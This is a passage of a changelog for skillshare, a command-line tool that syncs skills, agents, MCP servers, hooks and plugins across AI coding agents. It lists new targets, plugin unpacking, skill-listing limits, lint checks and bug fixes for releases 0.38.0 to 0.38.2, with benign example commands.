- **`install` no longer crashes on clone progress** — Git clone progress rewrote the spinner's text while another goroutine drew it, which now and then crashed `install` with a nil pointer. The spinner now keeps its text under a lock. Refs: #1290.

## [0.38.2] - 2026-12-09

### New Features

#### Targets

- **Muse Code target** — Muse Code reads skills from `~/.config/muse/skills`, agents from `~/.config/muse/agents`, project instructions from `AGENTS.md` and MCP servers from its `settings.json`, and you had to set these up by hand. A built-in `muse` target now syncs skills, agents and `AGENTS.md`, using the shared `.agents/` folders in projects, and `skillshare mcp` writes its servers. Muse refuses to start when `settings.json` has no `schema_version`, so skillshare adds `schema_version: 1` when it is missing and leaves your other settings alone. Pasted MCP JSON with an `mcp_servers` table is now read as Muse instead of being rejected. Hooks and plugins are not synced yet, because Muse does not document their formats. The dashboard also gains logos for Muse Code, MiniMax Code, GitLab Duo, Continue, Command Code and CUGA. See [Supported targets](https://skillshare.runkids.cc/docs/reference/targets/supported-targets). Thanks to @sebb3 for the request. Refs: #1274, #1278.
- **Agents sync to Junie** — Junie CLI loads custom subagents from Markdown files, the format skillshare already syncs to Claude and Cursor, but the path had to be set by hand in `config.yaml`. The `junie` target now syncs agents to `~/.junie/agents` and, in projects, `.junie/agents`. Thanks to @AlloyaJohn for the request. Refs: #1269, #1270.
- **Tools that move `~/.config` follow `XDG_CONFIG_HOME`** — OpenCode, Crush, Kilo Code, Muse Code, Goose and Zed use `$XDG_CONFIG_HOME` instead of `~/.config` when it is set, and skillshare's MCP settings already followed them there, but skills, agents and instruction files still went to `~/.config`, where these tools do not look. They now follow the variable on the platforms each tool honors it: Goose only on Linux and macOS, Zed only on Linux. A skills path that `init` or `target add` wrote as the old `~/.config` default follows too; a path you chose stays. Nothing is deleted: the next `sync` links into the new folder. See [Environment variables](https://skillshare.runkids.cc/docs/reference/appendix/environment-variables). Refs: #1277, #1280.

#### Init

- **Pick any tool when setting up a project** — `skillshare init -p` offered only the tools whose folders it found, so a new project could not pick any. The list now has every tool: the ones found in the project start checked and come first, then `universal` (`.agents/skills`, read by many tools) in bold, then the rest. The tools that read `universal`'s folder are listed above the list, so none is cut off at the edge of the terminal. See [init](https://skillshare.runkids.cc/docs/reference/commands/init). Refs: #1281.
- **Checklists are easier to use while filtering** — in a long checklist, such as picking tools or skills to install, space typed into the filter instead of checking the row, and rows checked earlier disappeared from view once you scrolled or filtered. Space now checks the highlighted row and keeps the filter open, and a line under the list names what is checked, for example `2 selected · claude, copilot`. Refs: #1281.
- **`init` no longer creates an empty agents folder** — `init` and `init -p` created `agents/` next to your skills even if you never add agents. The first command that adds an agent, such as `skillshare install`, now creates it; to write an agent by hand, create the folder first. `--git-root agents` still creates it for its repo, and `uninstall agents` reports "No agents found" instead of failing when the folder does not exist. Refs: #1281.

## [0.38.1] - 2026-12-08

### New Features

#### Dashboard

- **Edit a target's filters in a dialog** — the filter card on a target's page packed include and exclude editing into the narrow right column. It now sums up the rules and how many skills sync, and **Edit filters** (**Set filters** when there are none) opens a dialog with the rules beside the rows they let through. A switch on each row excludes it or adds it back, typing suggests names and a pattern, and three or more rules that share a start can merge into one pattern when that changes no row. A pattern skillshare cannot read is refused in the field instead of breaking the preview. Changes show on the page at once: **Cancel** puts back the rules the dialog opened with, and the page's **Save** writes them. Project pages use the same dialog. See [Web dashboard](https://skillshare.runkids.cc/docs/reference/commands/ui). Refs: #1268.
- **Target options explain themselves on hover** — on a target's page, mode and naming share one card, and each option shows its description in a tooltip instead of a paragraph under it; **prefixed** says why it needs copy mode. The skill listing limit keeps its setting name behind an icon. Refs: #1268.
- **Pick plugins to import one Agent at a time** — the Plugins page's import dialog listed every Agent's plugins in one long scroll, so the Agent with something to import was easy to miss. It now lists the Agents on the left with how many of their plugins are picked, and the chosen Agent's plugins on the right, like the hooks and MCP import dialogs. It opens on the first Agent with something to import, picks stay as you switch Agents, and an Agent whose plugins could not be read is marked in the list.

### Bug Fixes

- **No solid strip across the filter card under Glass: Everywhere** — the filter card's sticky title painted a solid band over the frosted card. The new summary card has no sticky title. Refs: #1268.

## [0.38.0] - 2026-12-08

### New Features

#### Plugins

- **Unpack an Agent Plugin into skills and MCP servers** — a plugin that follows the Agent Plugins format (a source with a root `plugin.json`) could only be used as a whole, so you could not keep just the skills and servers you wanted and have every Agent get them. `skillshare plugin unpack` takes the skills and portable MCP servers out of the plugin and keeps them as ordinary resources: skills land in your skills source, servers in `mcp.servers`, and the usual `skillshare sync` writes them to every configured Agent. Nothing is installed as a native plugin; hooks, commands, agents and non-portable servers are listed as skipped. Skills and servers are chosen separately with an include list (`--skills`, `--mcp`), an exclude list (`--exclude-skills`, `--exclude-mcp`), everything (`--all-skills`, `--all-mcp`) or none (`--no-skills`, `--no-mcp`); `--target` sets which Agents get the servers and `--into DIR` puts the skills in their own folder. Every skill is audited first, and a finding at or above the block threshold stops the whole unpack or update before anything is written. An unpacked plugin owns what it wrote: a skill or server of yours with the same name stops `unpack` unless `--force`, an item you edited afterwards is skipped by `plugin update` and reported as `modified`, and an update that changes what a server runs (its command, args or URL) stops until you confirm it in a terminal or pass `--yes`. `plugin check`, `update` and `remove` handle unpacked plugins, `plugin list` shows them under **Unpacked plugins (bundles)**, and `skillshare update`, `uninstall`, `move` and the dashboard's SKILL.md editor refuse a plugin's skill and name the `plugin` command to use. The dashboard's Plugins page gets an **Add plugin** flow with a dry-run review, lists unpacked plugins with their update status, and offers update, change what they add, and remove. See [Unpack an Agent Plugin](https://skillshare.runkids.cc/docs/reference/commands/plugin#unpack). Thanks to @garysassano for the request and the contribution. Refs: #1181, #1185, #1227, #1228.
  ```bash
  skillshare plugin unpack owner/repo --dry-run --json              # list what the plugin contains
  skillshare plugin unpack owner/repo --skills review,lint --mcp docs
  skillshare sync --all                                             # deliver them to the Agents
  ```
- **Turn a plugin off on one machine only** — `plugin disable` writes `sync: false` into `config.yaml`, so in a config shared across machines it switched the plugin off everywhere, even for a plugin that only works where its binary or browser exists. `plugin enable` and `plugin disable` now take `--machine-local`, which saves the selection in this machine's plugin state and leaves the shared config alone. Here, `sync plugins`, `update --all` and `check` follow it, and `plugin list` and `inspect` mark the target `enabled on this machine only` or `disabled on this machine only`; other machines keep the shared selection. Choosing what the shared config already selects, a plain `enable` or `disable`, or removing the target drops the override, and so does another machine removing the target from the shared config. The dashboard marks such targets **This machine only** and adds **Set for this machine only…** to a plugin's menu, with one switch per Agent and **Restore**. See [This machine only](https://skillshare.runkids.cc/docs/reference/commands/plugin#machine-local). Thanks to @salmonumbrella for the request. Refs: #1169, #1253.
  ```bash
  skillshare plugin disable review --target codex --machine-local --no-tui
  ```
- **Share a Claude or Codex plugin by its native ID** — a plugin installed from the Agent's own marketplace could only be shared as a source recipe or a per-machine import, so a new machine either reinstalled it from source or showed "Import required" until someone imported it by hand. A binding can now declare `native: NAME@MARKETPLACE`, with an optional `marketplace:` (a GitHub `owner/repo` or a Git URL) that sync adds first when the machine does not have it. Skillshare does not review plugins from an Agent's marketplace, so the install needs approval: the terminal wizard and the dashboard approve it when you apply the plan they show, and without them sync skips it until you run `plugin sync --accept-native`. `plugin import --share` writes the declaration from an installed plugin and replaces the binding's source; a marketplace added from a local folder or pinned to a ref is refused, because other machines cannot add it the same way. A machine that installed the old source switches to the native ID on its next approved sync. Claude works in global and project mode, Codex in global only. A non-interactive apply of a blocked plan now prints the plan first, so you see which target blocks and why instead of a bare error. See [Native IDs shared across machines](https://skillshare.runkids.cc/docs/reference/commands/plugin#native-ids). Thanks to @rafi for the request. Refs: #1190, #1239.
  ```bash
  skillshare plugin import review@claude-plugins-official --from claude --name review --share --no-tui
  skillshare plugin sync --accept-native     # approve the native install without the wizard
  ```
- **Plugin sync skips an Agent whose CLI is missing, and `sync --all --plugins`** — one global config shared across machines binds packages to Agents that not every machine has, and on a machine without one Agent's CLI, `sync plugins` applied nothing at all, even for packages bound only to installed Agents. Plugin sync now leaves a target whose CLI it cannot find, prints one `skipped: <agent> (not installed here)` line per Agent, lists it in `skippedTargets` with `--json`, and applies the rest with exit 0. Nothing the skipped Agent owns is touched, and its receipts and pending removals wait for the CLI. A target you name with `--target`, an installed CLI that fails, and every other blocker still stop the sync. Plugins stay out of plain `sync --all`, because plugin sync runs each Agent's native installer (network, source snapshots, more ways to fail); `sync --all --plugins` opts in. The plugin step runs last, does not run after an earlier step failed, adds a `plugins` section to `--json`, and `--plugins` without `--all` is an error. See [Sync Plugins](https://skillshare.runkids.cc/docs/reference/commands/sync#sync-plugins). Thanks to @rafi for the request. Refs: #1189, #1202.
  ```bash
  skillshare sync --all --plugins --dry-run --json
  ```

#### MCP

- **Replace a conflicting Agent entry from `sync mcp`** — when an Agent file already held an entry Skillshare does not manage, `sync mcp` blocked, and only the dashboard's **Replace with source** button could resolve it, so scripts and terminal-only setups had to edit the Agent file by hand. `--replace-entry <target>:<server>` applies the same per-entry replacement. Only the named entries are replaced, each write keeps its usual backup, and any other conflict still blocks. A `target:server` that names no synced entry is rejected, and one flag covers that server in the Agent's global file and in every `mcp.projects` folder where it conflicts. A blocked sync now suggests the flags that would settle it, keeping `-g` or `-p`; it suggests nothing while an entry owned by another live Skillshare configuration is in the plan, since that stays a conflict whatever you pass. The flag is also completed in every shell. See [Take over an entry an Agent already has](https://skillshare.runkids.cc/docs/reference/commands/mcp#take-over-an-entry-an-agent-already-has). Thanks to @garysassano for the contribution. Refs: #1185.
  ```bash
  skillshare sync mcp --replace-entry cursor:docs --dry-run
  skillshare sync mcp --replace-entry cursor:docs
  ```

#### Hooks

- **Keep another tool's hooks out of Skillshare's way** — a tool that installs its own native hooks and rewrites them on every upgrade kept showing as unmanaged: `hooks list` marked them with `!`, the dashboard kept its notice up, and `hooks import` offered them although managing them would fight the tool. `hooks.external` in the config names such hooks by command or by file name, with `*` matching any run of characters. Matching hooks are listed apart as `external`, left out of the unmanaged count and the notice, and skipped by `hooks import` unless you name them. An event counts only when every handler in it runs a matching command, and a Copilot hooks file only when every hook in it matches. The rules live in the config, so every machine using it applies them; the global list also covers `hooks.projects` roots, and a project config has its own. `hooks external` lists each rule with the hooks it ignores, and `add` and `remove` take `--command` or `--file`, show the hooks the rule matches before writing, take `--dry-run` and `--json`, and are written to the operation log. `remove` refuses a rule that is not in the list, a pattern the shell split into several words is refused with a hint to quote it, and removing one of two rules that ignore the same hook does not list that hook as unmanaged again. In the dashboard's **Hooks in targets** dialog, **Ignore this hook** opens a dialog with the hook's Agent, file and commands, a suggested rule and every hook it would ignore before you add it; **Ignored hooks** lists the rules, and removing one asks first. See [Hooks another tool installs](https://skillshare.runkids.cc/docs/reference/commands/hooks#external). Thanks to @rafi for the request. Refs: #1191, #1206, #1207, #1209.
  ```bash
  skillshare hooks external add --command '*/moshi-hook *'   # shows the hooks it ignores, then adds the rule
  skillshare hooks external                                  # each rule with the hooks it ignores
  skillshare hooks external remove --command '*/moshi-hook *'
  ```
- **`hooks list --json` shows the commands each change writes** — a command found in a shared hooks file such as `~/.claude/settings.json` could not be traced to the Skillshare entry that wrote it without reading the source config, so agents and other installers misread managed hooks as their own. Each plan change to a shared hooks file now carries `commands`, the command strings it runs per native event; a row that removes an entry lists what it takes out. The field is left out for code Agents, Copilot and Git, whose files already name the entry. An Antigravity block's commands, here and for ignored hooks, are listed in event order, so the output no longer changes between runs. See [Commands](https://skillshare.runkids.cc/docs/reference/commands/hooks#commands). Thanks to @salmonumbrella for the request and the contribution. Refs: #1188, #1248, #1250.

#### Skill listing limits

- **Compare skill listings with each Agent's own limit, and raise it from `skills.listing_budget`** — Claude Code, Codex, Copilot, Qwen Code and Antigravity show the model the names and descriptions of their skills only up to a limit of their own and hide the rest without saying so. The one `warn_always_loaded_tokens` threshold warned at 10,000 tokens while Claude Code already drops descriptions past about 2,000, and nothing told you how to raise the Agent's limit. `sync`, `sync -p` and `analyze` now compare each target's listing with the limit its Agent applies, in the Agent's own unit: estimated tokens, or characters for Copilot and Qwen Code. The limit is the target's `skills.listing_budget` when it applies, else the value already in the Agent's setting, else the documented default, and the warning names which one. A global `sync`, from the CLI or the dashboard, writes `listing_budget` to Claude Code's `skillListingBudgetFraction` in `settings.json` or Codex's `skills.max_context_tokens` in `config.toml`, following `CLAUDE_CONFIG_DIR`, `CODEX_HOME` and the `config_dir` of an account target. It keeps the rest of the file, comments included, and writes only a key it set itself: a value set or changed outside skillshare is reported as `Skill listing limit not written` and left in place, and removing `listing_budget` removes only a key skillshare still owns. A settings file that cannot be read or written fails the run, `--dry-run` prints `Would set` without writing, each write keeps a backup of the replaced value, and a second `sync` that starts while one writes these keys stops with an error. The `universal` target is compared with Codex's limit because Codex reads `~/.agents/skills`. The `copilot` limit is the one VS Code applies, and the warning says Copilot CLI documents none. Antigravity's limit is shared with MCP tools, so the comparison adds the tool definitions the last `mcp check --live` counted. Claude Code and VS Code leave a skill with `disable-model-invocation: true` out of their listings, so such a skill does not count there. A project sync only compares and never changes an Agent's user-wide setting, and a budget on an Agent without a known limit is ignored with a warning. The same warning appears in the `analyze` terminal UI, in `analyze --json` and on the dashboard's **Context** page, with the target to raise it on. See [Skill Listing Limits](https://skillshare.runkids.cc/docs/reference/commands/sync#skill-listing-limits) and [Skill listing limit](https://skillshare.runkids.cc/docs/reference/targets/configuration#skills-listing-budget). Thanks to @HopefulDavid for the request and the proposal. Refs: #1212, #1213, #1214, #1237.
  ```bash
  skillshare analyze claude --no-tui   # compares claude's listing with Claude Code's limit
  skillshare sync                      # writes skills.listing_budget to the Agent's setting
  ```
- **Show and set a target's skill listing limit on the dashboard** — raising a hidden listing meant editing the config by hand. A target's page on the dashboard now shows one card with how much of the Agent's limit its listing uses, where the limit comes from, whether the next sync still has to write the budget or a value set outside skillshare blocks it, and a field to set `skills.listing_budget` in the Agent's own unit (empty clears it). The field appears only for Claude Code and Codex in global mode, because only those have a setting a global sync writes; other Agents and project targets say the Agent sets the limit. A target with skills off still shows the card, counting the folder its Agent reads. The **Sync** page lists the listing settings a sync set, changed or removed; when one fails, it shows the failure next to the results the run had already synced instead of only an error. `skillshare doctor` reports an unreadable listing record as a `skill_listing` error, since it stops every global sync from writing these settings until repaired. See [Skill Listing Limits](https://skillshare.runkids.cc/docs/reference/commands/sync#skill-listing-limits). Refs: #1225, #1238.

#### Analyze

- **Lint token budgets and file hygiene, and fail CI with `--fail-on`** — `analyze` checked a skill's structure and description but not how much it costs or what it ships. It now warns with `description-over-token-budget` (name and description over about 300 estimated tokens), `body-over-token-budget` (body over about 5000 estimated tokens, the Agent Skills recommendation), `hidden-files` and `symlinks`. `hidden-files` skips git's files, `.skillignore`, OS metadata such as `.DS_Store` and anything your `ignore:` patterns keep out of sync. A `SKILL.md` that cannot be read is now the error `unreadable-skill-file` instead of passing as clean. `analyze --fail-on error` or `--fail-on warning` exits 1 when a skill has lint issues at that severity or worse, skips the terminal UI, and checks the skills a target holds even when the source is empty; with `--json` the output is unchanged and only the exit code differs. See [Skill Quality Lint](https://skillshare.runkids.cc/docs/reference/commands/analyze#skill-quality-lint). Thanks to @salmonumbrella for the contribution. Refs: #1173.
  ```bash
  skillshare analyze --fail-on warning --no-tui   # exit 1 on any warning or error
  skillshare analyze claude --fail-on error       # only the skills claude holds
  ```
- **Count Oh My Pi skill loads, and name the targets that counted the same load** — Oh My Pi users saw no usage at all: `analyze` read only Claude Code, Codex and Pi logs, and `universal`, the folder OMP shares with Codex and Pi, had no counts because its tool keeps no log. OMP's skill loads are now counted for the folder they came from, subagent logs included, and a target whose tool keeps no readable log is counted from the logs of the tools that read its folder, including a second Codex, Pi or OMP account. The `omp` target now declares `~/.agents/skills` and a project's `.claude/skills` as folders it also reads, so `doctor` and `sync` treat it like Pi and OpenCode. A load can count for more than one target, for example `codex` and `universal`, which both use `~/.agents/skills`; each such target now names the others under **Also counted for**, `--json` carries them as `usage.shared`, and the terminal UI and the Context page's note say the same. Where counts come from other tools' logs, the unused line, `--json` (`from`) and the dashboard name those tools, since a tool such as Cursor keeps no log. See [Skill Usage](https://skillshare.runkids.cc/docs/reference/commands/analyze#skill-usage). Thanks to @rafi for the request. Refs: #1192, #1203, #1204, #1205.

#### Projects and extras

- **Declare extras inside a project, and edit them anywhere** — a project's own files, such as its `AGENTS.md`, had to be a separate top-level extra pointing at the project folder, so moving, removing or localizing the project left that extra behind and nothing checked that the two agreed. A `projects` entry in `config.yaml` can now list `extras`. Their source defaults to `extras/projects/<name>`, their targets resolve against the project folder, and each is named `<project>@<extra>`. They sync with the other extras, follow the project when it is saved on this machine only, appear in `project show` and `extras list`, and are listed, compared and synced read-only in the dashboard. `project sync` and `--sync` sync them, and `project remove` takes their files out of the folder, except a target that a remaining extra still delivers to the same place, such as a shared import into the project's `CLAUDE.md`. Every `extras` command and the dashboard take `<project>@<extra>`, run with `-g`, and the dashboard edits them on the project's new **Extras** tab. Target paths are relative to the project folder and a path that leaves it is refused; `--prune` on `remove` and `--remove-target` clears what stops being delivered. A top-level extra whose source holds a project extra's source is refused, so one file is never delivered twice. Symlink mode with `--force` used to delete whatever real folder sat at the target; it now replaces the folder only when it holds nothing but what sync placed, and otherwise refuses and names the files. See [Extras of a project](https://skillshare.runkids.cc/docs/reference/commands/extras#project-extras). Thanks to @rafi for the request. Refs: #1226, #1234, #1235.
  ```bash
  skillshare extras init app@rules --target .claude/rules
  skillshare extras init app@instructions --file AGENTS.md
  skillshare extras remove app@rules --prune
  ```
- **Keep synced files out of each project's git status** — skills, agents and extras that sync writes into a project checkout showed up in `git status` as new files, and adding them to `.gitignore` changes the repository for everyone. A project can now set `git_exclude`, or you can set `projects_git_exclude` for every project, and sync lists what it delivered in the checkout's `.git/info/exclude`, which Git reads but never commits. Nothing in the repository changes, your own lines in that file stay as they are, and linked worktrees work. A path the repository already tracks is never listed, and `doctor` warns about it. `project remove` deletes the block, and the dashboard's project page has a **Keep synced files out of git status** checkbox under the targets. A dashboard save of a project no longer drops its custom name. See [Keep synced files out of git status](https://skillshare.runkids.cc/docs/reference/commands/project#git-exclude). Refs: #1229.
  ```bash
  skillshare project edit shop-web --git-exclude --sync
  skillshare project edit shop-web --no-git-exclude
  ```

#### Skills

- **Find skills installed twice and pick one copy to keep** — installing a skill from a repo and again into a group folder leaves two copies from the same source. Both sync to every target, and a target `exclude` written for one copy's name misses the other. `doctor` now warns about these sets and suggests a `disable` for all but one copy, with `--global` or `--project` for the source it checked, and `status` counts them. The dashboard marks them with a **Duplicate** tag on the **Skills** page, in a notice on the Dashboard and Doctor pages, and **Choose which to keep…** compares two copies side by side, then disables the others. Disabling the top-level copy of such a pair now writes `/name` to `.skillignore`, which matches only that copy, where a bare name also hid the folder copy; `enable` removes that line, including after the skill moved to another folder, and editing or reading the top-level skill no longer reaches the nested copy. After an install, uninstall, move or trash restore, the Doctor page no longer shows a duplicate set that is gone, and its summary follows your language. See [Duplicate Installs](https://skillshare.runkids.cc/docs/reference/commands/doctor#duplicate-installs). Thanks to @GratefulDave for the report. Refs: #1201, #1211.
- **Group skills by repo and switch their targets for the whole group** — skills installed one by one from the same GitHub repository were listed as unrelated rows, and the target menus offered a single choice that rewrote each skill's own `targets` field, so turning one target off for a repository meant editing frontmatter skill by skill. Grouped by source, skills from one repository, whether installed over https or ssh, now share a group named `owner/repo`. **Set targets** opens one switch per target with how many of the skills each one gets, on a group heading, a skill's right-click menu, the selection bar and the tree view. Turning a target off asks first, then adds the skills' names to that target's `exclude`, so the next sync removes them there; turning it on takes those entries off again and widens a non-empty `include`. Only entries that are exactly a skill's name are removed, and a notice says how many skills another pattern still keeps out. Symlink-mode targets and targets a skill's own `targets` field leaves out are shown locked; **Remove the targets limit** clears that field. See [Dashboard Pages](https://skillshare.runkids.cc/docs/reference/commands/ui#dashboard-pages). Thanks to @GratefulDave for the report. Refs: #1201, #1224.

#### CLI

- **`--json` for `disable` and `enable`** — a script that disabled or enabled skills had to parse text rows to learn what happened, and could not tell how many skills a glob hit. `--json` now prints one result per argument as typed, in the shape the dashboard's batch toggle returns: `success`, `disabled`, `error` and a `summary` of `updated`, `unchanged` and `failed`. A glob also reports `matched`, a dry run lists the matching paths, and `ignore_file` names the file written, which is `.agentignore` with `--kind agent`. A `!` pattern reports `disabled: false` under `disable`, and an argument that is only partly blocked fails with a message saying how many skills were applied and which were blocked. A failure before anything is written prints `{"error": ...}` and exits 1, and a result blocked by another rule exits 1 after the document. See [JSON Output](https://skillshare.runkids.cc/docs/reference/commands/enable#json-output). Thanks to @Lilykos for the request and the contribution. Refs: #1218, #1261.
  ```bash
  skillshare disable my-draft --json
  skillshare disable "draft-*" --dry-run --json
  ```

#### Targets

- **Claw Code target** — `claw` syncs skills to `~/.claw/skills` globally, or the folder `CLAW_CONFIG_HOME` selects, and to `.claw/skills` in a project. Claw Code also reads the shared `.omc/skills`, `.codex/skills` and `.claude/skills` roots, a project's `.agents/skills` and `~/.claude/skills/omc-learned`, and keeps one skill per name, so `doctor` counts those folders for overlap checks. `claw-code` works as an alias. See [Claw Code, DeepSeek Harness and GitLab Duo](https://skillshare.runkids.cc/docs/reference/targets/supported-targets#claw-code-deepseek-harness-and-gitlab-duo). Thanks to @salmonumbrella for the contribution. Refs: #1186.
- **JCode target** — `jcode` syncs skills to `~/.jcode/skills` globally and `.jcode/skills` in a project. JCode also reads `~/.agents/skills` globally and `.agents/skills` and `.claude/skills` in a project, keeping one skill per name, so a skill excluded from the `jcode` target that still reaches it through `universal`'s folder is now reported by `doctor`. `JCODE_HOME` is not followed: give the target an explicit path if you set it. See [JCode](https://skillshare.runkids.cc/docs/reference/targets/supported-targets#jcode). Thanks to @salmonumbrella for the contribution. Refs: #1216, #1251.
- **CUGA Agent project target** — `skillshare init` did not detect CUGA Agent and `--targets cuga` was rejected as unknown. `cuga` now syncs to `.cuga/skills` in a project. It is project-only, with no global default, since CUGA's global folder is a legacy path read only with `root = "global_cuga"`. CUGA ships with `[skills] enabled = false`, so synced skills stay hidden until you enable them in its `settings.toml`. See [CUGA](https://skillshare.runkids.cc/docs/reference/targets/supported-targets#cuga). Thanks to @salmonumbrella for the contribution. Refs: #590, #1215.

### Bug Fixes

- **Skillshare finds the CLI that OpenCode Desktop bundles** — OpenCode Desktop ships its CLI as `opencode-cli` inside the app and does not put it on `PATH`, so with only the desktop app installed Skillshare could not run `opencode --version`. Every OpenCode hook import or sync failed with a missing command, and plugin commands reported the OpenCode target as missing. Hooks and plugin commands now look for `SKILLSHARE_OPENCODE_CLI`, then `opencode` on `PATH`, then the CLI the desktop app bundles, in the stable, Beta and Dev channel folders (stable first) on macOS, Windows and Linux, and in the folders earlier releases installed into. An account's `cli`, even `opencode`, is run as configured, and when nothing is found Skillshare still runs `opencode`, so the existing errors are unchanged. See [`SKILLSHARE_OPENCODE_CLI`](https://skillshare.runkids.cc/docs/reference/appendix/environment-variables#skillshare_opencode_cli). Thanks to @HopefulDavid for the report and the contribution. Refs: #1194, #1195.
- **A target whose filters select nothing is reported or rejected** — a target or project with an `include` list and `exclude: ["*"]` synced nothing, and `sync`, `status` and `doctor` all passed, so it looked configured while delivering nothing. `sync` now also warns when `exclude` removes every skill the `include` selects, and for agents also when an `include` matches no agent; `doctor` reports both for skills and agents as a warning under the target and a `skills_filter_<target>` or `agents_filter_<target>` check in `--json`. They skip symlink mode and a partial source, where filters do not apply. An `include` list with an `exclude` made only of `*` is now invalid config: `sync` skips that target, `status`, `doctor` and `target list` name it, and the `target` and `project` commands, the target list terminal UI and the dashboard refuse to save it. A target with skills off is not rejected for its skills filters, but turning skills on from the dashboard or `target --skills true` now checks them. `sync --json` carries each target's warnings in its `details` entry, `sync agents --json` prints one row per agent target (it printed nothing), `sync --all --json` adds them as `agents`, and `status` prints the warnings and adds `filter_warnings` to `targets` and `agents.targets` in `--json`. See [Per-target include/exclude filters](https://skillshare.runkids.cc/docs/reference/commands/sync#per-target-includeexclude-filters). Thanks to @GratefulDave for the report. Refs: #1242, #1245.
- **Account targets are checked against their own Agent's folders** — an account target such as `codex-work` or `claude-work` was looked up by its own name, which no built-in tool has, so it lost the folders its Agent reads. With skills off, the dashboard did not say Codex still reads `universal`'s folder, the listing card had no usage, turning `universal` off did not name it, and `doctor`'s cross-scope check never read the account's own skills folder, so a project skill clashing with a skill synced there went unreported. An account that names its Agent by an alias such as `oh-my-pi` lost every folder outside its config directory, such as `~/.agents/skills`, and `doctor` reported every same-named skill in a shared folder as one that may leak. Accounts now resolve through their Agent, with paths inside the Agent's config directory moved into the account's own, and `doctor` names the folders an account skips because of an environment variable. Symlink-mode account targets stay out of the cross-scope check. See [Another account of an Agent](https://skillshare.runkids.cc/docs/reference/targets/configuration#agent-config-dir). Refs: #1240, #1241, #1244, #1246, #1247.
- **`doctor` and `sync -p` find targets that read another target's folder in a project** — in project mode, `doctor`'s `cross_target_discovery` check, the `sync -p` overlap hint and the dashboard's overlap count never matched anything, so a target such as `omp` or `cursor` that reads `claude`'s `.claude/skills` was not reported, and `doctor -p` did not name the environment variable that stops OpenCode reading `.claude/skills`. In global mode, the targets of registered projects (`app@goose`) took their scan rules from their own name and never saw that `goose` reads the `.claude/skills` that `app@claude` writes. Both are now reported; a target for tools that share a folder reads what each of them reads, and its suggestion drops the tool from the project because a project's target cannot be removed on its own. A project that declares no skills only prunes the shared folder, and `doctor`, `sync` and the dashboard now say so instead of warning about duplicate skills, and keep that project's target when they suggest which targets to stop. See [Path Overlap](https://skillshare.runkids.cc/docs/reference/commands/doctor#path-overlap). Refs: #1252, #1254, #1255.
- **`target remove` warns when another target still reads the copies it leaves** — removing a target copies its synced skills back as real files, or keeps its copies in copy mode, and a tool that stays configured and also reads that folder, such as `goose` with a project's `.claude/skills` or `opencode` with `~/.claude/skills`, keeps loading them although they no longer follow the source. `target remove`, `target remove -p`, `project edit`, `project remove` and the dashboard's remove now name the targets that still read the folder, and `--dry-run` previews the same warning once per folder. A folder that linked to an empty source leaves no copies and no warning. The sync docs said `goose`'s sync cleans `.claude/skills` after `claude` is dropped; that holds only for a hand edit of the project config. See [target remove](https://skillshare.runkids.cc/docs/reference/commands/target#target-remove). Refs: #1254, #1255.
- **`analyze` no longer counts Claude Code's `.trash` folder** — Claude Code sets old copies of claude.ai skills aside in `skills/.trash/<id>/<name>`, and `analyze` listed each as a local skill and added its description to the always-loaded estimate, though Claude Code does not load it; the dashboard's Context view and `sync`'s context budget showed the same inflated total. Hidden folders in a target are now skipped, as agents skip them when they load skills. Copies skillshare manages there, such as a source `.system/x` synced as `.system__x`, and the `.system` folder of built-in skills Codex installs still count. See [What It Does](https://skillshare.runkids.cc/docs/reference/commands/analyze#what-it-does). Thanks to @Lilykos for the report. Refs: #1208, #1210.
- **Pi project agents sync to `.pi/agents`** — Pi had no project agents folder, so syncing a managed Pi project skipped its selected agents without a warning. Project agents now go to `.pi/agents`, the folder compatible Pi extensions read; global Pi targets still receive no agents. Pi needs an extension such as pi-subagents to load them, and skillshare does not check that it is installed. See [Agents](https://skillshare.runkids.cc/docs/understand/agents#supported-targets). Thanks to @ajanderson1 for the report. Refs: #1257, #1259.
- **A project whose agents reach no tool now warns** — a project registered with agents on but only tools that have no project agents folder (for example `codex`) synced nothing and said nothing. `project add`, `project edit` (also with `--scan`) and `sync` now warn `No agents folder: <tools>` in text and `--json` when none of the project's tools takes agents. When only some lack a folder, text `sync` output names them in a dim note and JSON stays quiet; the scan warns only when it registers a folder with these settings. See [`No agents folder: <targets>`](https://skillshare.runkids.cc/docs/troubleshooting/common-errors#warning-no-agents-folder-targets). Thanks to @ajanderson1 for the report. Refs: #1257, #1260.
- **`disable` refuses a name that matches nothing** — a typo such as `disable my-dratf` wrote a line that matched no skill and reported success, so the skill stayed enabled. A skill name or path with no glob characters that matches nothing now exits 1 before anything is written, including names prefixed with `!`, and `disable --kind agent` does the same with `no agent matches`; a folder name still passes. Globs are still saved when they match nothing, so they apply to future installs, and a plain glob prints how many it matched, with a `!` marker for zero. See [How It Works](https://skillshare.runkids.cc/docs/reference/commands/enable#how-it-works). Thanks to @NieZhuZhu for the contribution. Refs: #1231, #1243.
- **`disable` and `enable` report each skill once, and their previews match the run** — `disable -g foo group/foo` run twice printed `group/foo  already disabled` twice, and a repeated argument such as `enable alpha alpha` printed a failure twice and ended with `could not enable alpha, alpha`. Each skill is now reported once. `--dry-run` listed every candidate line, said `would be added` for a skill the run reports as `already disabled`, and said `not disabled` with exit 0 for a skill that `.skillignore.local` or a `!` rule keeps in place and that the run refuses. The preview, in text and with `--json`, now shows what the run would report, including why a skill is blocked, and still writes nothing. See [Examples](https://skillshare.runkids.cc/docs/reference/commands/enable#examples). Refs: #1265.
- **Read-only project commands no longer create a project** — `status -p`, `list -p`, `diff -p`, `target list -p` and `sync --dry-run -p` in a folder with no project initialized one and wrote `.skillshare/config.yaml`, `skills/` and `agents/`. They now leave the folder untouched and say to run `skillshare init -p`, with `{"error": ...}` under `--json`. A `.skillshare/` folder that holds only logs, such as the leftovers of a failed `sync mcp -p`, counts as no project too, and `target <name> --dry-run` refuses the same way. Write commands such as `install`, `sync`, `update`, `uninstall` and `target add` still initialize a project, but their `--dry-run` previews refuse a fresh folder, and a failed command in a folder that is not a project leaves nothing behind. `sync agents`, `sync extras`, `sync --all` and `sync hooks` initialize like plain `sync` instead of failing with `project config not found`, and `audit`, `check`, `analyze` and `doctor` word the missing project alike, as JSON under `--json`. `update --json` and `update agents --json` now carry a top-level `error` when the update fails as a whole, and `install -p --dry-run --json` in a fresh folder prints only `{"error": ...}`. A shared repo whose `.skillshare/.gitignore` lists `config.yaml` still regenerates it on any command. See [Missing config](https://skillshare.runkids.cc/docs/understand/project-skills#missing-config). Thanks to @NieZhuZhu for the contribution and @Lilykos for the report. Refs: #1221, #1232, #1264.
